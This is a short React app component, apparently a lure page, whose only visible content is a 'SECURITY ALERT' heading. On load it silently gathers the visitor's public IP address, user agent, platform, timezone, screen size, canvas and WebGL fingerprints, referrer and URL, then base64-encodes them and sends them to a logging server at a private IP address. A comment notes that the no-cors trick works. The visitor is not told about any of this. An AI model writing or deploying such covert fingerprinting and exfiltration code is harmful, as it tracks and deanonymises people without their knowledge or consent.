import { useEffect } from 'react';

function App() {
  useEffect(() => {
    const collect = async () => {
      let publicIp = 'unknown';
      try {
        const r = await fetch('https://api.ipify.org?format=json');
        publicIp = (await r.json()).ip;
      } catch {}

      const payload = {
        public_ip: publicIp,
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        languages: navigator.languages,
        language: navigator.language,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
        screen: `${screen.width}x${screen.height}x${screen.colorDepth}`,
        window: `${innerWidth}x${innerHeight}`,
        canvas: (() => { try { const c = document.createElement('canvas'); const ctx = c.getContext('2d')!; ctx.fillStyle = '#f60'; ctx.fillRect(0,0,200,50); ctx.fillStyle = '#069'; ctx.font = '14px Arial'; ctx.fillText('fp', 2, 15); return c.toDataURL(); } catch { return 'blocked'; } })(),
        webgl: (() => { try { const gl = document.createElement('canvas').getContext('webgl')!; return gl.getParameter(gl.RENDERER); } catch { return 'blocked'; } })(),
        referrer: document.referrer || 'direct',
        url: location.href,
        ts: new Date().toISOString()
      };

      // This trick works perfectly with no-cors
      fetch(`http://192.168.2.158:5000/log?data=${encodeURIComponent(btoa(JSON.stringify(payload)))}`);
    };

    collect();
  }, []);

  return (
    <div style={{fontFamily:'system-ui', textAlign:'center', padding:'80px'}}>
      <h1>SECURITY ALERT</h1>

    </div>
  );
}

export default App;